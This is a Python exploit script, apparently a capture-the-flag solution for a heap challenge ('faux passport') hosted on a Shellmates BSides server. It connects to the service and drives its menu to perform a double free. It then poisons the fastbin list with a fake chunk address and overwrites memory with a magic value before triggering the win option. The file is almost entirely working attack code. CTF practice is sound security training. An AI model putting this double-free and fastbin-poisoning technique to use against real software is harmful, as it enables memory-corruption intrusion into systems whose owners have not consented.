import struct, socket, sys, time
p64 = lambda x: struct.pack('<Q', x)
FAKE_CHUNK = 0x602120
SZ = 0x38

class IO:
    def __init__(self, host, port, timeout=8):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)
        self.buf = b''
    def recvuntil(self, marker):
        while marker not in self.buf:
            c = self.s.recv(4096)
            if not c: raise EOFError('buf='+repr(self.buf[-300:]))
            self.buf += c
        idx = self.buf.index(marker) + len(marker)
        out, self.buf = self.buf[:idx], self.buf[idx:]
        return out
    def send(self, data):
        self.s.sendall(data)
    def drain(self, secs=2):
        self.s.settimeout(secs)
        out=b''
        try:
            while True:
                c=self.s.recv(4096)
                if not c: break
                out+=c
        except socket.timeout:
            pass
        return out

def sign(io):
    io.recvuntil(b'> '); io.send(b'1\n')
    io.recvuntil(b'Name: ')
    io.send(b'A'*8 + b'\x41')

def declare(io, idx, size, data):
    io.recvuntil(b'> '); io.send(b'3\n')
    io.recvuntil(b'Index: '); io.send(f'{idx}\n'.encode())
    io.recvuntil(b'Size: '); io.send(f'{size}\n'.encode())
    io.recvuntil(b'Contents: '); io.send(data)

def drop(io, idx):
    io.recvuntil(b'> '); io.send(b'4\n')
    io.recvuntil(b'Index: '); io.send(f'{idx}\n'.encode())

io = IO('pwn-fauxpassport.challenges.bsides.shellmates.club', 11405, timeout=8)
print(io.recvuntil(b'Welcome to the borders!').decode(errors='replace')[-80:], flush=True)
sign(io)
declare(io, 0, SZ, b'a'*SZ)
declare(io, 1, SZ, b'b'*SZ)
drop(io, 0)
drop(io, 1)
drop(io, 0)
declare(io, 2, SZ, p64(FAKE_CHUNK) + b'c'*(SZ-8))
declare(io, 3, SZ, b'd'*SZ)
declare(io, 4, SZ, b'e'*SZ)
declare(io, 5, SZ, b'Z'*8 + p64(0x1337))
io.recvuntil(b'> '); io.send(b'5\n')
out = io.drain(3)
print(out.decode(errors='replace'))
